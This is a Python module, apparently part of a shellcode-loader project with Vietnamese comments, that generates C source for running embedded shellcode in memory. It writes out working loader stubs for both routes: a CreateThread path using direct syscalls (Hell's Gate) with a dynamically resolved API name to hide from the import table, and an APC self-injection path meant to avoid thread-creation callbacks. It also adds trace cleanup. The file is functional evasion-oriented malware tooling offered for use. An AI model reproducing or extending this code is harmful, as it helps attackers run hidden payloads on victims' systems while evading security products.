"""
Module 3 — Execute shellcode in memory.

Phase 3C.1: CreateThread pattern (đơn giản nhất).
Phase 3C.2: APC injection (thêm sau).

Sinh C stub cho pattern:
    VirtualAlloc(RW) → memcpy → VirtualProtect(RX) → CreateThread → Wait
"""

from __future__ import annotations

from src.common.logger import get_m3_logger
from src.m3_loader.builder import c_bytes_array, c_uint_array
from src.m3_loader.cleanup import generate_cleanup_stub


_log = get_m3_logger()


# ══════════════════════════════════════════════════════════════════════════
# PHASE 3C.1 — CREATE THREAD STUB
# ══════════════════════════════════════════════════════════════════════════

def generate_execute_stub_createthread() -> str:
    """
    Sinh C function `execute_shellcode_createthread()` dùng Native API Syscalls.
    """
    return r"""
// ═══════════════════════════════════════════════════════════════════════
// Phase 3C.1 + 3E: Execute shellcode via CreateThread (Syscall bypass)
// ═══════════════════════════════════════════════════════════════════════

#include <winternl.h>

int execute_shellcode_createthread(
    const unsigned char* sc,
    unsigned int sc_size
) {
    void* exec_mem = NULL;
    SIZE_T region_size = (SIZE_T)sc_size;
    HANDLE h_thread = NULL;
    ULONG old_protect = 0;

    // [1] Allocate PAGE_READWRITE bằng Syscall
    NTSTATUS status = sys_NtAllocateVirtualMemory(
        GetCurrentProcess(),
        &exec_mem,
        0,
        &region_size,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );

    if (status != 0 || !exec_mem) {
        printf("ERROR: NtAllocateVirtualMemory failed (status=0x%lX)\n", status);
        return -1;
    }

    // [2] Copy shellcode vào vùng nhớ
    memcpy(exec_mem, sc, sc_size);

    // [3] Chuyển RW -> RX (W^X) bằng Syscall
    status = sys_NtProtectVirtualMemory(
        GetCurrentProcess(),
        &exec_mem,
        &region_size,
        PAGE_EXECUTE_READ,
        &old_protect
    );

    if (status != 0) {
        printf("ERROR: NtProtectVirtualMemory failed (status=0x%lX)\n", status);
        return -2;
    }

    // [4] Tạo thread thực thi (Dynamic Resolution để né IAT)
    char func_name[] = {'C','r','e','a','t','e','T','h','r','e','a','d','\0'};
    typedef HANDLE (WINAPI *pCreateThread_t)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    
    pCreateThread_t pCreateThread = (pCreateThread_t)GetProcAddress(GetModuleHandleA("kernel32.dll"), func_name);
    
    h_thread = pCreateThread(
        NULL, 0,
        (LPTHREAD_START_ROUTINE)exec_mem,
        NULL, 0, NULL
    );
    
    if (!h_thread) {
        printf("ERROR: CreateThread failed (code=%lu)\n", GetLastError());
        return -3;
    }

    // [5] Chờ shellcode chạy xong
    WaitForSingleObject(h_thread, INFINITE);
    CloseHandle(h_thread);

    cleanup_traces(exec_mem, sc_size);

    return 0;
}
"""

def generate_execute_stub_apc() -> str:
    """
    Sinh C function `execute_shellcode_apc()`.

    Pattern: VirtualAlloc(RW) → memcpy → VirtualProtect(RX)
             → QueueUserAPC(self) → SleepEx(0, TRUE).

    Không tạo thread mới → tránh PsSetCreateThreadNotifyRoutine callback.
    """
    return r"""

// Phase 3C.2: Execute shellcode via APC Injection

typedef void (*shellcode_fn_t)(void);

/**
 * APC callback — chạy khi thread vào alertable state.
 * Param = địa chỉ shellcode (đã cấp phát + execute).
 */
static void CALLBACK apc_shellcode_callback(ULONG_PTR param) {
    shellcode_fn_t fn = (shellcode_fn_t)param;
    fn();
}

int execute_shellcode_apc(
    const unsigned char* sc,
    unsigned int sc_size
) {
    void* exec_mem = NULL;
    DWORD old_protect = 0;
    DWORD queued;

    // [1] Allocate PAGE_READWRITE
    exec_mem = VirtualAlloc(
        NULL, sc_size,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );
    if (!exec_mem) {
        printf("ERROR: VirtualAlloc failed (code=%lu)\n", GetLastError());
        return -1;
    }

    // [2] Copy shellcode
    memcpy(exec_mem, sc, sc_size);

    // [3] RW → RX (W^X)
    if (!VirtualProtect(exec_mem, sc_size, PAGE_EXECUTE_READ, &old_protect)) {
        printf("ERROR: VirtualProtect failed (code=%lu)\n", GetLastError());
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return -2;
    }

    // [4] Queue APC vào current thread
    queued = QueueUserAPC(
        (PAPCFUNC)apc_shellcode_callback,
        GetCurrentThread(),
        (ULONG_PTR)exec_mem
    );
    if (queued == 0) {
        printf("ERROR: QueueUserAPC failed (code=%lu)\n", GetLastError());
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return -3;
    }

    // [5] Alertable state — trigger APC dispatch
    // SleepEx(0, TRUE): timeout 0ms, alertable = TRUE.
    // Khi thread alertable + có APC queued → OS dispatch APC → chạy callback.
    SleepEx(0, TRUE);

    // Note: nếu shellcode detach (EXITFUNC=thread) → SleepEx không return
    //       (thread đã exit bởi shellcode). Đây là behavior đúng.
    return 0;
}
"""

def generate_main_body_execute(
    output_path: str = "",
    shellcode_var: str = "g_shellcode",
    shellcode_len_var: str = "g_shellcode_len",
) -> str:
    """
    Sinh C main body: gọi execute_shellcode_createthread.

    Args:
        output_path: Nếu non-empty → ghi kết quả ra file (không cần thiết Phase 3C).
        shellcode_var: Tên C variable chứa shellcode.
        shellcode_len_var: Tên C variable chứa length.
    """
    return f"""
int main(void) {{
    printf("[+] Loader starting (Phase 3C.1 — CreateThread)\\n");
    printf("[+] Shellcode size: %u bytes\\n", {shellcode_len_var});
    printf("[+] Executing...\\n");

    int rc = execute_shellcode_createthread({shellcode_var}, {shellcode_len_var});
    if (rc != 0) {{
        printf("[-] Execution failed (rc=%d)\\n", rc);
        return 1;
    }}

    printf("[+] Shellcode executed successfully\\n");
    return 0;
}}
"""

def generate_full_execute_source(
    shellcode: bytes,
    phase: str = "3c1",
) -> str:
    """
    Sinh full C source cho Phase 3C: embed shellcode + execute stub.

    Args:
        shellcode: Raw shellcode bytes.
        phase:     "3c1" (CreateThread) hoặc "3c2" (APC).

    Returns:
        Full C source code.
    """
    if phase not in ("3c1", "3c2"):
        raise ValueError(f"phase must be '3c1' or '3c2', got {phase!r}")

    # Import ở đây để tránh vòng lặp import (circular import) nếu có
    from src.m3_loader.syscall import generate_syscall_stub

    declarations = (
        c_bytes_array(shellcode, "g_shellcode") + "\n"
        + f"static const unsigned int g_shellcode_len = {len(shellcode)};"
    )

    # Stub chứa toàn bộ code Native API (Hell's Gate)
    syscall_stub = generate_syscall_stub()

    if phase == "3c1":
        stub = generate_execute_stub_createthread()
        exec_call = "execute_shellcode_createthread(g_shellcode, g_shellcode_len)"
        technique = "CreateThread (Syscall)"
    else:
        stub = generate_execute_stub_apc()
        exec_call = "execute_shellcode_apc(g_shellcode, g_shellcode_len)"
        technique = "APC Injection"

    main = f"""
int main(void) {{
    printf("[+] Loader starting (Phase 3E — {technique})\\n");
    printf("[+] Shellcode size: %u bytes\\n", g_shellcode_len);
    printf("[+] Executing...\\n");

    int rc = {exec_call};
    if (rc != 0) {{
        printf("[-] Execution failed (rc=%d)\\n", rc);
        return 1;
    }}

    printf("[+] Shellcode executed successfully\\n");
    return 0;
}}
"""

    return f"""/*
 * Execute test — Phase {phase.upper()} ({technique})
 * Auto-generated by src/m3_loader/execute.py
 */

#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <windows.h>
#include <winternl.h>

{declarations}

{syscall_stub}

{generate_cleanup_stub()}

{stub}

{main}
"""

 
__all__ = [
    "generate_execute_stub_createthread",
    "generate_execute_stub_apc",
    "generate_main_body_execute",
    "generate_full_execute_source",
]